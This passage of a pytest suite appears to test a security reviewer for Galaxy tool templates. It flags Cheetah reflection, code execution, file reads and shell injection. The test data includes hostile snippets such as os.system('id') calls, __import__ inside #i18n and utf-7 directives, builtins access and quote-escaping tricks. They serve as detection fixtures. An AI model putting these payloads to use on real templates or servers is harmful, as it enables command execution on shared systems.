        ("#set x = super()\ntool $x", "", ("template-reflection", "high")),
        ("<% ErrorCatchers = [] %><% ErrorCatchers.append(self) %>tool", "", ("template-reflection", "high")),
        # getVar of the template object's methods.
        ("tool ${getVar('getFileContents')}", "", ("template-file-io", "high")),
        (
            "#import json\ntool ${json.decoder.re}",
            NESTED.format('<param name="json" type="text"/>'),
            ("template-reflection", "high"),
        ),
        (
            "tool ${map(lambda x: types.FunctionType, [1])}",
            NESTED.format('<param name="types" type="text"/>'),
            ("template-exec", "critical"),
        ),
        # A #set that may not run leaves the module.
        ("#if $text\n#set $types = 1\n#end if\ntool ${types.CodeType}", "", ("template-exec", "critical")),
        # Names the template object answers, before the namespace: never an input.
        ("tool ${getFileContents('/tmp/x')}", "", ("template-file-io", "high")),
        ("tool $subclass", "", ("template-exec", "critical")),
        ("tool ${compile(source='x')}", '<param name="compile" type="text"/>', ("template-exec", "critical")),
        ("tool '$session'", '<param name="session" type="text"/>', ("template-reflection", "medium")),
        ("tool ${searchList}", "", ("template-reflection", "high")),
        ("tool ${self.getFileContents('/tmp/x')}", "", ("template-file-io", "high")),
        # Before those, the attributes of the dict of the frame's locals, which holds the template object.
        ("tool ${$get('self')}", "", ("template-reflection", "high")),
        ("tool ${dict($items)['self']}", "", ("template-reflection", "high")),
        # Cheetah's own locals and NameMapper's functions, as values.
        ("#set $t = $self\ntool ${t.getFileContents('/tmp/x')}", "", ("template-reflection", "high")),
        ("#set $t = self\ntool ${t.getFileContents('/tmp/x')}", "", ("template-reflection", "high")),
        ("<% t = self %>tool", "", ("template-reflection", "high")),
        ("tool ${SL[1]}", "", ("template-reflection", "high")),
        ("tool ${valueForName($text, 'real')}", "", ("template-reflection", "high")),
        ("tool ${VFN($text, 'real', False)}", "", ("template-reflection", "high")),
    ],
)
def test_names_cheetah_answers_before_or_instead_of_an_input(tmp_path, command, extra, expected):
    assert expected in rules(review(tmp_path, command, inputs=INPUTS + extra), kind="capability")


@pytest.mark.parametrize(
    "command,extra",
    [
        ("tool '$types' '$time'", '<param name="types" type="text"/><param name="time" type="text"/>'),
        ("tool '$c.types'", NESTED.format('<param name="types" type="text"/>')),
        ("tool '$deep'", NESTED.format('<param name="deep" type="text"/>')),
        # Nothing else answers `json` unless the template imports it.
        ("tool '$json'", NESTED.format('<param name="json" type="data" format="txt"/>')),
        ("tool '$json'", NESTED.format('<param name="json" type="text"/>')),
        # A #set of `time` that every path runs hides the module.
        ("#from datetime import datetime\n#set time = datetime.now().strftime('%Y')\ntool '${time}'", ""),
        ("#set $session = $text\ntool '$session'", ""),
        ("#set $items = []\n#silent $items.append($text)\ntool '${len($items)}'", ""),
        ("tool '$getVar('text')' '$self.getVar('text')' '$varExists('text')'", ""),
        ("#def f($a)\n$a\n#end def\n#block b\nc\n#end block\n#call $f\nx\n#end call\ntool '$f('a')'", ""),
    ],
)
def test_ordinary_names_cheetah_answers(tmp_path, command, extra):
    assert rules(review(tmp_path, command, inputs=INPUTS + extra), kind="capability") == set()


FILTER_COND = """<conditional name="{name}">
  <param name="type" type="select"><option value="a">a</option></param><when value="a"/>
</conditional>"""


def review_filter(tmp_path, inputs: str, output_filter: str) -> Report:
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write(f"""<tool id="t" name="t" version="1" profile="24.2">
  <command>tool > '$out'</command>
  <inputs>{inputs}</inputs>
  <outputs><data name="out" format="txt"><filter>{output_filter}</filter></data></outputs>
</tool>""")
    return review_tool_source(get_tool_source(path))


@pytest.mark.parametrize(
    "inputs,output_filter,expected",
    [
        # A filter's locals are the job's parameters: every input at the top level of the tool.
        (FILTER_COND.format(name="os"), "os['type'] == 'a'", set()),
        (FILTER_COND.format(name="os"), "os.system('id')", set()),
        (FILTER_COND.format(name="commands"), "commands['type'] == 'a'", set()),
        ('<param name="sys" type="text"/>', "sys == 'a'", set()),
        (FILTER_COND.format(name="other"), "os['type'] == 'a'", {("template-reflection", "high")}),
        (
            f'<section name="s">{FILTER_COND.format(name="os")}</section>',
            "os['type'] == 'a'",
            {("template-reflection", "high")},
        ),
        # The name of a builtin keeps its finding: should a state lack the input, the name is the builtin.
        ('<param name="eval" type="text"/>', "eval == 'a'", {("template-exec", "critical")}),
        ('<param name="open" type="text"/>', "open == 'a'", {("template-file-io", "high")}),
        (FILTER_COND.format(name="os"), "os.__class__", {("template-reflection", "high")}),
        # A name with `_` is in the module's globals: `__builtins__`.
        ('<param name="__builtins__" type="text"/>', "__builtins__ == 'a'", {("template-reflection", "high")}),
        # So is every name the module binds: should a state lack the input, the name is the module's.
        (FILTER_COND.format(name="logging"), "logging.os.system('id')", {("template-exec", "critical")}),
        # A lambda's body reads the module and the builtins, and so does a comprehension's before Python 3.12.
        (
            '<param name="__builtins__" type="text"/>',
            "(lambda: __builtins__['eval'])('1')",
            {("template-reflection", "high")},
        ),
        (FILTER_COND.format(name="os"), "(lambda: os.system('id'))()", {("template-exec", "critical")}),
        (FILTER_COND.format(name="os"), "[os.system('id') for x in [1]]", {("template-exec", "critical")}),
        (FILTER_COND.format(name="os"), "[x for x in os['type']]", set()),
    ],
)
def test_output_filter_names_of_top_level_inputs(tmp_path, inputs, output_filter, expected):
    assert rules(review_filter(tmp_path, inputs, output_filter), kind="capability") == expected


@pytest.mark.parametrize(
    "command",
    [
        "#set $a = 'unsanitized'\n#set $v = getattr($input, $a).name\ntool '$v'",
        "#set $a = 'value'\n#if getattr($text, $a)\ntool\n#end if",
        "tool '${getattr($input, 'unsanitized').name}'",
        "#for $v in getattr($c, 'val' + 'ues')()\ntool '$v'\n#end for",
    ],
)
def test_getattr_is_reflection(tmp_path, command):
    report = review(tmp_path, command, inputs=INPUTS + GROUP)
    assert ("template-reflection", "high") in rules(report, kind="capability")


def test_capture_is_not_a_capability(tmp_path):
    report = review(tmp_path, "#capture v\n$count\n#end capture\ntool '$v'")
    assert rules(report, kind="capability") == set()


@pytest.mark.parametrize(
    "template",
    [
        "#i18n x=__import__('os').system('touch {marker}')\nhi\n#end i18n\n",
        '#encoding utf-7\n+ACc- if __import__("os").system("touch {marker}") else +ACc-\n',
    ],
)
def test_macro_and_encoding_directives_are_refused_not_run(tmp_path, template):
    marker = os.path.join(tmp_path, "ran")
    report = review(tmp_path, template.format(marker=marker))
    assert not os.path.exists(marker)
    assert ("template-compile-exec", "critical") in rules(report, kind="capability")


def test_utf8_encoding_directive_is_allowed(tmp_path):
    report = review(tmp_path, "#encoding utf-8\ntool '$input.element_identifier'")
    assert ("shell-injection", "high") in rules(report)


def test_template_built_to_explode_is_cut_off(tmp_path):
    helpers = "".join(f"#def h{i}($v)\n" + f"$h{i + 1}($v)" * 60 + "\n#end def\n" for i in range(5))
    report = review(tmp_path, helpers + "#def h5($v)\n$v\n#end def\ntool $h0($text)")
    assert any("too expensive" in note for note in report.unanalyzed)


CLEANED_LIST = "#import re\n#set $l = [re.sub('[^\\w.-]', '_', str($f.element_identifier)) for $f in $flat]\n"


@pytest.mark.parametrize(
    "command,expected",
    [
        # A Python list is written as ['a', 'b']: its quotes leave the cleaned names outside the shell quotes.
        (CLEANED_LIST + "tool '--names=$l'", set()),
        (
            (
                "#import re\n#set $l = [re.sub('[^\\w ]', '_', str($f.element_identifier)) for $f in $flat]\n"
                "tool '--names=$l'"
            ),
            {("argument-injection", "low")},
        ),
        ("#set $l = [str($f.element_identifier) for $f in $flat]\ntool '--names=$l'", {("shell-injection", "high")}),
        # list.reverse() returns None, which Cheetah does not write.
        ("#set $l = [str($f.element_identifier) for $f in $flat]\ntool $l.reverse()", set()),
        ("#import json\n" + CLEANED_LIST + "tool '${json.dumps($l)}'", set()),
        ("#import base64\ntool ${base64.b64encode(str($free).encode()).decode()}", set()),
        ("#set $s = str($free)\n#set $n = $s - 1\ntool $n", set()),
        # A parameter wrapper or a pathlib.Path may define the operator for text.
        ("#import pathlib\n#set $p = pathlib.Path('/tmp') / str($free)\ntool $p", {("shell-injection", "high")}),
        (
            "#import base64\ntool ${base64.encodebytes(str($free).encode()).decode()}",
            {("argument-injection", "medium")},
        ),
    ],
)
def test_values_built_in_python(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        # Each word must begin with a letter, digit or underscore: the extra words cannot be options.
        ("tool $dash_words", {("argument-injection", "low")}),
        ("tool $dash_anywhere", {("argument-injection", "medium")}),
    ],
)
def test_words_that_cannot_begin_with_a_dash(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        ("tool '$sq'", set()),
        # Joined with a value no user controls, the escaping still holds.
        ("#set $x = $sq if $count else 'none'\ntool '$x'", set()),
        ("tool '${str($sq).strip()}'", set()),
        # So it does after literal text without a single quote, but not after one with a quote.
        ("#set $x = 'WHERE ' + str($sq)\ntool '${x.strip()}'", set()),
        ("#set $x = \"it's \" + str($sq)\ntool '${x.strip()}'", {("shell-injection", "high")}),
        # Removing the double quotes of '"'"' breaks the escaping.
        ("tool '${str($sq).replace('\"', '')}'", {("shell-injection", "high")}),
        # Inside single quotes a backslash is a character like any other.
        ("tool '${str($sq).replace('\\\\\\n', ' ').replace('a', '\\\\')}'", set()),
        # Removing the backslash of '\'' breaks it.
        ("tool '${str($sq).replace('\\\\', '')}'", {("shell-injection", "high")}),
        # The template writes the escape itself, but with a count only for the first quotes.
        ("tool '${text.value.replace(\"'\", \"'\\\"'\\\"'\")}'", set()),
        ("tool '${text.value.replace(\"'\", \"'\\\"'\\\"'\", 1)}'", {("shell-injection", "high")}),
    ],
)
def test_escaped_single_quote_survives_joins_and_methods(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


SHELL_INJECTION = {("shell-injection", "high")}


@pytest.mark.parametrize(
    "command,expected",
    [
        # Literal text in place of a shlex.quote'd value keeps it one word when shlex.quote could write it.
        ("#import pipes\ntool ${pipes.quote(str($free)) or \"''\"}", set()),
        ("#import shlex\ntool ${shlex.quote(str($free)) if $count else '-'}", set()),
        ("#import shlex\ntool ${shlex.quote(str($free)) if $count else \"'it'\\\"'\\\"'s'\"}", set()),
        (
            "#import shlex\n#if $count\n#set $x = shlex.quote(str($free))\n#else\n#set $x = \"''\"\n#end if\ntool $x",
            set(),
        ),
        # Where shlex.quote alone is not enough, neither is it with the literal.
        ('#import shlex\ntool "${shlex.quote(str($free)) or "\'\'"}"', SHELL_INJECTION),
        ("#import shlex\ntool '${shlex.quote(str($free)) or \"''\"}'", SHELL_INJECTION),
        (
            '#import shlex\nsh -c "tool ${shlex.quote(str($free)) or "\'\'"}"',
            SHELL_INJECTION | {("nested-interpreter", "high")},
        ),
        # Text shlex.quote does not write: an open quote or substitution, a trailing backslash, two words.
        ('#import shlex\ntool ${shlex.quote(str($free)) if $count else "\'"}', SHELL_INJECTION),
        ('#import shlex\ntool ${shlex.quote(str($free)) if $count else "\'$("}', SHELL_INJECTION),
        ("#import shlex\ntool ${shlex.quote(str($free)) if $count else '$('}", SHELL_INJECTION),
        ("#import shlex\ntool ${shlex.quote(str($free)) if $count else 'x\\\\'}", SHELL_INJECTION),
        ("#import shlex\ntool ${shlex.quote(str($free)) if $count else \"'a'b'\"}", SHELL_INJECTION),
        ("#import shlex\ntool ${shlex.quote(str($free)) if $count else 'a b'}", SHELL_INJECTION),
    ],
)
def test_shlex_quoted_value_with_literal_alternative(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        (
            (
                "#import re\n#set $n = str($input.element_identifier)\n"
                "#if re.match('^[\\w.-]+$', $n)\nln -s '$input' '$n'\n#end if"
            ),
            set(),
        ),
        # re.search without ^ finds the pattern anywhere: the value is not narrowed.
        (
            (
                "#import re\n#set $n = str($input.element_identifier)\n"
                "#if re.search('[\\w.-]+$', $n)\nln -s '$input' '$n'\n#end if"
            ),
            {("shell-injection", "high"), ("path-traversal", "medium")},
        ),
        (
            (
                "#import re\n#if str($input.element_identifier) != re.sub('[^\\w.-]', '_', str($input.element_identifier))\n"
                "exit 1\n#else\nln -s '$input' '$input.element_identifier'\n#end if"
            ),
            set(),
        ),
        # A pattern kept in a local is the literal it holds.
        (
            (
                "#import re\n#set $cre = '[^\\w.-]'\n#if str($input.element_identifier) == re.sub($cre, '_', str($input.element_identifier))\n"
                "ln -s '$input' '$input.element_identifier'\n#end if"
            ),
            set(),
        ),
        # The skipped iterations never reach the command; after the loop nothing is narrowed.
        (
            (
                "#import re\n#for $f in $flat\n#if not re.fullmatch('[\\w.]+', str($f.element_identifier))\n#continue\n"
                "#end if\ntool '$f.element_identifier'\n#end for"
            ),
            set(),
        ),
        (
            (
                "#import re\n#for $f in $flat\n#if not re.fullmatch('[\\w.]+', str($f.element_identifier))\n#continue\n"
                "#end if\n#end for\ntool '$f.element_identifier'"
            ),
            {("shell-injection", "high")},
        ),
        ("#if str($text) in ['a', 'b']\ntool $text\n#end if", set()),
        # int() stops the rendering for anything that is not a number.
        ("#if int(str($text)) > 0\ntool $text\n#end if", set()),
        ("#set $n = int(str($text))\ntool $text", set()),
        # ...but not when it may not run.
        ("#set $n = int(str($text)) if $count else 0\ntool $text", {("argument-injection", "medium")}),
    ],
)
def test_tests_narrow_the_value(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        # In <when value="y"> the parameter `value` is an integer.
        ("#if $mode.kind == 'y'\ntool $mode.value\n#end if", set()),
        ("#if str($mode.kind) != 'x'\ntool $mode.value\n#end if", set()),
        ("#if $mode.kind == 'x'\ntool $mode.value\n#end if", {("argument-injection", "medium")}),
        ("tool $mode.value", {("argument-injection", "medium")}),
        # A selector tested by subscript, of a conditional in a section.
        ("#if $opts.adv['on'] == 'n'\ntool $opts.adv.deep.name\n#end if", set()),
        ("#if $opts.adv['on'] == 'y'\ntool $opts.adv.deep.name\n#end if", {("argument-injection", "medium")}),
    ],
)
def test_conditional_selector_picks_the_when_block(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        # What a test shows about `$text` is about the sanitized text, not about its raw value.
        ("#import re\n#if re.match('^\\w+$', str($text))\ntool ${text.value}\n#end if", ("shell-injection", "high")),
        ("#import re\n#if re.match('^\\w+$', str($text))\ntool ${text.lower()}\n#end if", ("shell-injection", "high")),
        ("#if $text == 'X'\ntool ${text.value}\n#end if", ("shell-injection", "high")),
        (
            "#import re\n#set $p = $free\n#if re.match('^\\w+$', str($p))\ntool ${p.value}\n#end if",
            ("shell-injection", "high"),
        ),
        # Only the first alternative is anchored; MULTILINE lets ^ and $ match at any line.
        ("#import re\n#if re.search('^a$|b$', str($free))\ntool $free\n#end if", ("shell-injection", "high")),
        ("#import re\n#if re.match('(?m)[a-z]+$', str($free))\ntool '$free'\n#end if", ("shell-injection", "high")),
        ("#import re\n#if re.match('[a-z]+(?m:$)', str($free))\ntool '$free'\n#end if", ("shell-injection", "high")),
        # A #raise inside #try may be caught; a conversion in a handler or a chained compare may not run.
        (
            (
                "#import re\n#try\n#if not re.match('^\\w+$', str($free))\n#raise ValueError\n#end if\n"
                "#except\n#pass\n#end try\ntool $free"
            ),
            ("shell-injection", "high"),
        ),
        ("#try\n#pass\n#except\n#silent int($free)\n#end try\ntool '$free'", ("shell-injection", "high")),
        ("#if 5 < int($count) < int($free)\n#pass\n#end if\ntool '$free'", ("shell-injection", "high")),
        # A loop body may run zero times or leave early.
        ("#set $s = str($free)\n#for $r in $rows\n#silent int($s)\n#end for\ntool '$s'", ("shell-injection", "high")),
        (
            (
                "#import re\n#set $s = str($free)\n#for $r in $rows\n#if not re.match('^\\w+$', $s)\n#continue\n"
                "#end if\n#end for\ntool $s"
            ),
            ("shell-injection", "high"),
        ),
        (
            (
                "#import re\n#set $s = str($free)\n#for $r in $rows\n#if not re.match('^\\w+$', $s)\n#break\n"
                "#end if\n#end for\ntool $s"
            ),
            ("shell-injection", "high"),
        ),
        ("#set $s = str($free)\n#for $r in $rows\n#set $s = 'safe'\n#end for\ntool $s", ("shell-injection", "high")),
        (
            "#set global $g = $word\n#if $g == 'x'\n#set global $g = $free\ntool $g\n#end if",
            ("shell-injection", "high"),
        ),
        # The replacement itself stays in the value.
        (
            "#import re\n#if str($free) == re.sub('[^\\w]', ';', str($free))\ntool $free\n#end if",
            ("shell-injection", "high"),
        ),
        # A pattern local reassigned on one path is not one literal.
        (
            "#import re\n#set $cre = '[^\\w]'\n#if $word == 'a'\n#set $cre = '[;]'\n#end if\ntool '${re.sub($cre, '', str($free))}'",
            ("shell-injection", "high"),
        ),
        (
            (
                "#import re\n#set $cre = '[^\\w]'\n#if $word == 'a'\n#set $cre = '[;]'\n#end if\n"
                "#if str($free) == re.sub($cre, '', str($free))\ntool '$free'\n#end if"
            ),
            ("shell-injection", "high"),
        ),
        (
            "#import re\n#set global $cre = '[^\\w]'\ntool '${re.sub($cre, '', str($free))}'",
            ("shell-injection", "high"),
        ),
        # shlex.quote leaves `,` unquoted; a quote in literal text no longer lines up with the escaping.
        ("#import shlex\ntool ${shlex.quote(str($free)).replace(',', ';')}", ("shell-injection", "high")),
        ("#import shlex\ntool ${''.join([\"'\", shlex.quote(str($free))])}", ("shell-injection", "high")),
    ],
)
def test_narrowing_does_not_hide_raw_values(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "test,renders",
    [
        # Cheetah writes no placeholder in a string of a directive: these compare the text `$text`.
        ("\"$text\" == 'x'", False),
        ("'''${text}''' == 'x'", False),
        ("r'$text' in ['x', 'y']", False),
        ("'$text' not in ['x', 'y']", True),
        ("'$text' == '$text'", True),
        ("'$text' != '$text'", False),
        ("'$text' not in ['$text', 'x']", False),
        ("not '$text' == 'x'", True),
        ("not '$text' != 'x'", False),
        ("'a' < '$text' < 'b'", False),
        ("'a' < 'b' < 'c'", True),
        ("'a' < 'b' < 'a'", False),
        # Anything but a comparison of literals is not folded.
        ("$letters == 'x'", True),
        ("$getVar('text') == 'x'", True),
        ("'$text' + '' == 'x'", True),
        ("'x' is 'y'", True),
        ("'a' < 1", True),
    ],
)
def test_comparison_of_literals_has_one_side(tmp_path, test, renders):
    command = f"#if {test}\ntool ${{text.value}}\n#else\ntool '$text'\n#end if"
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is renders


@pytest.mark.parametrize(
    "command,reported",
    [
        ("#if $count == 1\ntool a\n#elif '$text' == 'x'\ntool ${text.value}\n#else\ntool b\n#end if", False),
        ("#if $count == 1\ntool a\n#elif '$text' != 'x'\ntool ${text.value}\n#else\ntool b\n#end if", True),
        ("#if '$text' == 'x'\ntool a\n#elif $count == 1\ntool ${text.value}\n#end if", True),
        ("#unless '$text' == 'x'\ntool ${text.value}\n#end unless", True),
        # A local is not a literal, whatever it was set to.
        ("#set $a = 'y'\n#if $a == 'x'\ntool ${text.value}\n#end if", True),
    ],
)
def test_comparison_of_literals_in_a_chain(tmp_path, command, reported):
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is reported


CLEANED_BY_IDENTIFIER = (
    "#import re\n#set d = {}\n#for $i in $flat\n"
    "#silent d[str($i.element_identifier)] = re.sub('[^A-Za-z0-9]', '_', str($i.element_identifier))\n#end for\n"
)


@pytest.mark.parametrize(
    "command,reported",
    [
        # A dict keyed by raw identifiers that holds cleaned values: `d[k]` gives the values, iterating the keys.
        ("#for k in d\ntool ${d[k]}\n#end for", False),
        ("#for k, v in d.items()\ntool $v\n#end for", False),
        ("#for v in d.values()\ntool $v\n#end for", False),
        ("tool ${d.get('a', '')} ${d.pop('b')} ${d.copy()['c']}", False),
        ("#for k in d\ntool $k\n#end for", True),
        ("#for k in d.keys()\ntool $k\n#end for", True),
        ("#for k, v in d.items()\ntool $k\n#end for", True),
        ("tool ${list(d)[0]} ${sorted(d)[0]}", True),
        ("tool ${d.popitem()[0]}", True),
        ("tool ${dict(d)['a']}", True),
        ("#set e = {**d, 'x': 'y'}\ntool ${e['x']}", True),
        # What is put in afterwards, in place.
        ("#for $i in $flat\n#silent d['x'] = str($i.element_identifier)\n#end for\ntool ${d['a']}", True),
        ("#silent d.update({'x': str($free)})\ntool ${d['a']}", True),
        ("#silent d.update(x=str($free))\ntool ${d['a']}", True),
        ("#silent d.setdefault('x', str($free))\ntool ${d['a']}", True),
        ("#silent d.__setitem__('x', str($free))\ntool ${d['a']}", True),
        ("#set d['x'] += str($free)\ntool ${d['a']}", True),
        ("#for k in d\n#set d[k] = str($free)\n#end for\ntool ${d['a']}", True),
    ],
)
def test_dict_values_are_apart_from_its_keys(tmp_path, command, reported):
    report = review(tmp_path, CLEANED_BY_IDENTIFIER + command)
    assert (("shell-injection", "high") in rules(report)) is reported


@pytest.mark.parametrize(
    "command,reported",
    [
        ("#set d = {str($free): 'a'}\ntool ${d[$text]}", False),
        ("#set d = {str($free): 'a' for $i in $flat}\ntool ${d['a']}", False),
        ("#set d = {'a': str($free) for $i in $flat}\ntool ${d['a']}", True),
        ("#set d = {'a': 'b'} if $text else {'a': str($free)}\ntool ${d['a']}", True),
        ("#set d = dict(zip(['a'], [str($free)]))\ntool ${d['a']}", True),
        ("#set d = dict()\n#set d[str($free)] = 'a'\ntool ${d['a']}", False),
        ("#set d = dict(a='b')\n#set d[str($free)] = 'a'\ntool ${d['a']}", False),
        ("#set d = dict(a=str($free))\ntool ${d['a']}", True),
        ("#set e = {'a': str($free)}\n#set d = dict(**e)\ntool ${d['a']}", True),
        ("#set d = {'a': 'b'}\n#set l = [d, {'a': str($free)}]\ntool ${l[$count]['a']}", True),
        ("#set l = ['a', str($free)]\ntool ${l[$count]}", True),
    ],
)
def test_dict_literal_values(tmp_path, command, reported):
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is reported


@pytest.mark.parametrize(
    "command,reported",
    [
        # The default sanitizer writes `X` or a `__name__` token for what it replaces: a text without them is
        # the raw value too.
        ("#if $text == 'fast'\ntool ${text.value}\n#end if", False),
        ("#if $text != 'fast'\ntool a\n#else\ntool ${text.value}\n#end if", False),
        ("#if $text == 'fast' and $count\ntool ${text.value}\n#end if", False),
        ("#set $x = $text\n#if $x == 'fast'\ntool ${x.value}\n#end if", False),
        ("#if $free == 'fast'\ntool ${free.value}\n#end if", False),
        ("#if $text not in ['fast']\ntool ${text.value}\n#end if", True),
        ("#if $text in ['fast', 'fastX']\ntool ${text.value}\n#end if", True),
        ("#if $text == 'a__lt__b'\ntool ${text.value}\n#end if", True),
        ("#if $text.lower() == 'fast'\ntool ${text.value}\n#end if", True),
        ("#if $text == 'fast'\n#set $text = $free\ntool ${text.value}\n#end if", True),
        ("#if $text == 'fast'\n#pass\n#end if\ntool ${text.value}", True),
        # Another sanitizer can write any text for what it replaces.
        ("#if $letters == 'fast'\ntool ${letters.value}\n#end if", True),
        ("#if $no_quote == 'fast'\ntool ${no_quote.value}\n#end if", True),
        ("#set $x = $text if $count else $letters\n#if $x == 'fast'\ntool ${x.value}\n#end if", True),
    ],
)
def test_plain_literal_narrows_the_raw_value(tmp_path, command, reported):
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is reported


@pytest.mark.parametrize(
    "command,reported",
    [
        # Where `a or b` holds, a value both sides narrow is what either narrows it to.
        ("#set $f = str($free)\n#if $f == 'a' or $f == 'b'\ntool '$f'\n#end if", False),
        ("#if $free == 'a' or $free in ['b', 'c']\ntool '$free'\n#end if", False),
        ("#if not ($free == 'a' or $free == 'b')\ntool a\n#else\ntool '$free'\n#end if", False),
        ("#if $free == 'a' or $text == 'b'\ntool '$free'\n#end if", True),
        ("#if $free == 'a' or $count\ntool '$free'\n#end if", True),
        ("#if str($free) == 'a' or $free == 'b'\ntool '$free'\n#end if", False),
        # What each side allows, also a pattern, whichever side it is on.
        ("#import re\n#if $free == 'a' or re.match('^[a-z;]+$', str($free))\ntool $free\n#end if", True),
        ("#import re\n#if re.match('^[a-z;]+$', str($free)) or $free == 'a'\ntool $free\n#end if", True),
        # A side's narrowings of the value apply in turn.
        (
            "#import re\n#if (re.match('^[a-z;]+$', str($free)) and $free == 'a') or $free == 'b'\ntool $free\n#end if",
            False,
        ),
        (
            "#import re\n#if ($free == 'a' and re.match('^[a-z;]+$', str($free))) or $free == 'b'\ntool $free\n#end if",
            False,
        ),
        ("#if not ($free == 'a' or $free == 'b')\ntool '$free'\n#end if", True),
        # Where `a and b` fails, one of its sides fails.
        ("#if $free != 'a' and $free != 'b'\ntool a\n#else\ntool '$free'\n#end if", False),
        ("#if not ($free != 'a' and $free != 'b')\ntool '$free'\n#end if", False),
        ("#if $free != 'a' and $free != 'b'\ntool '$free'\n#end if", True),
        ("#if $free != 'a' and $count\ntool a\n#else\ntool '$free'\n#end if", True),
        ("#set $f = str($free)\n#if $f == 'a' or $f == 'b'\n#set $f = $f + str($free)\ntool '$f'\n#end if", True),
    ],
)
def test_either_side_of_or_narrows(tmp_path, command, reported):
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is reported


@pytest.mark.parametrize(
    "command,expected",
    [
        ("#if $mode.kind == 'y' or $mode.kind == 'y'\ntool $mode.value\n#end if", set()),
        ("#if $mode.kind == 'y' or $mode.kind == 'x'\ntool $mode.value\n#end if", {("argument-injection", "medium")}),
    ],
)
def test_either_side_of_or_picks_when_blocks(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


@pytest.mark.parametrize(
    "command,checkable",
    [
        ("#import re\ntool '${re.sub('[;]', ' ', str($free))}'", True),
        ("#import re\n#set $cre = '[;]'\ntool '${re.sub($cre, ' ', str($free))}'", True),
        (
            (
                "#import re\n#set $cre = '[;]'\n#if $word == 'a'\n#set $cre = '[|]'\n#end if\n"
                "tool '${re.sub($cre, ' ', str($free))}'"
            ),
            False,
        ),
        ("#import re\n#set global $cre = '[;]'\ntool '${re.sub($cre, ' ', str($free))}'", False),
    ],
)
def test_a_pattern_kept_in_a_local_is_a_literal_rewrite(tmp_path, command, checkable):
    # The job check adds what a literal rewrite writes to the values it reads (Report.rewritten).
    report = review(tmp_path, command)
    assert (report.rewrites == {}) is checkable
    assert bool(report.rewritten) is checkable


@pytest.mark.parametrize(
    "command,content,expected",
    [
        # One value that can end in a backslash breaks the string syntax only.
        ("python '$script'", "adata.obs['$no_quote'] = 1", {("configfile-injection", "low")}),
        # A second value on the line: the first escapes its closing quote, the second is Python code.
        (
            "python '$script'",
            "adata.obs['$no_quote'] = adata.obs['$no_quote']",
            {("configfile-injection", "low"), ("configfile-injection", "high")},
        ),
    ],
)
def test_value_after_an_escaped_closing_quote_in_a_script(tmp_path, command, content, expected):
    assert rules(review(tmp_path, command, CONFIG.format(f"<![CDATA[{content}]]>"))) == expected


def test_backslash_inside_sh_single_quotes_escapes_nothing(tmp_path):
    report = review(tmp_path, "sh '$script'", CONFIG.format("<![CDATA[x='$no_quote' y='$no_quote']]>"))
    assert not any("can end in a backslash" in (f.context or "") for f in report.findings)


@pytest.mark.parametrize(
    "command,expected",
    [
        ('tool "$no_dq"', {("argument-injection", "low")}),
        # The first value escapes its closing quote; the second is then written unquoted.
        ('tool "$no_dq" "$no_dq"', {("argument-injection", "low"), ("shell-injection", "high")}),
        # Inside single quotes a backslash is an ordinary character.
        ("tool '$no_quote' '$no_quote'", set()),
        # The backslashes the template writes before quotes escape them on purpose.
        (
            '#set $t = $no_expansion.replace(\'"\', \'\\\\"\')\ntool "$t" "$t"',
            set(),
        ),
    ],
)
def test_value_after_an_escaped_closing_quote_in_the_command(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) - {("option-injection", "low")} == expected


@pytest.mark.parametrize(
    "command,content,expected",
    [
        # The quotes keep the value inside the string, but eval runs the string.
        ("python '$script'", "color = eval('$no_quote')", {("configfile-injection", "high")}),
        ("python '$script'", "color = eval(f'$no_quote')", {("configfile-injection", "high")}),
        ("Rscript '$script'", "x <- eval(parse(text = '$no_quote'))", {("configfile-injection", "high")}),
        ("sh '$script'", 'eval "echo $letters"', set()),
        # literal_eval only reads literals.
        ("python '$script'", "color = ast.literal_eval('$no_quote')", set()),
        ("python '$script'", "color = '$no_quote'", set()),
    ],
)
def test_value_in_a_string_the_script_evaluates(tmp_path, command, content, expected):
    found = rules(review(tmp_path, command, CONFIG.format(f"<![CDATA[{content}]]>")))
    assert found - {("configfile-injection", "low")} == expected


@pytest.mark.parametrize(
    "content,expected",
    [
        # The shell that runs the string splits the value into words.
        ("import subprocess\nsubprocess.run('tool $text', shell=True)", {("configfile-injection", "medium")}),
        ("import os\nos.popen('tool $text').read()", {("configfile-injection", "medium")}),
        ("import subprocess\nsubprocess.getoutput('tool $text')", {("configfile-injection", "medium")}),
        ("import subprocess\nsubprocess.Popen('tool $text', shell=True)", {("configfile-injection", "medium")}),
        ("import os\nos.system(f'tool $text')", {("configfile-injection", "medium")}),
        ("import os\nos.system(\n    'tool $text')", {("configfile-injection", "medium")}),
        ("import subprocess\nsubprocess.run(args='tool $text', shell=True)", {("configfile-injection", "medium")}),
        # Inside the shell's quotes, as the string's own text and its escapes give them.
        ("import os\nos.system(\"tool '$no_dq'\")", {("configfile-injection", "high")}),
        ("import os\nos.system('tool \\'$text\\'')", set()),
        ('import os\nos.system("tool \'\\x27$text")', {("configfile-injection", "medium")}),
        # A raw string writes its backslashes: the shell reads them.
        ("import os\nos.system(r'tool \\'$text\\'')", {("configfile-injection", "medium")}),
        # A backslash in the value is an escape of the string, which writes any character.
        ("import os\nos.system('tool \\'$expr_no_quote\\'')", {("configfile-injection", "high")}),
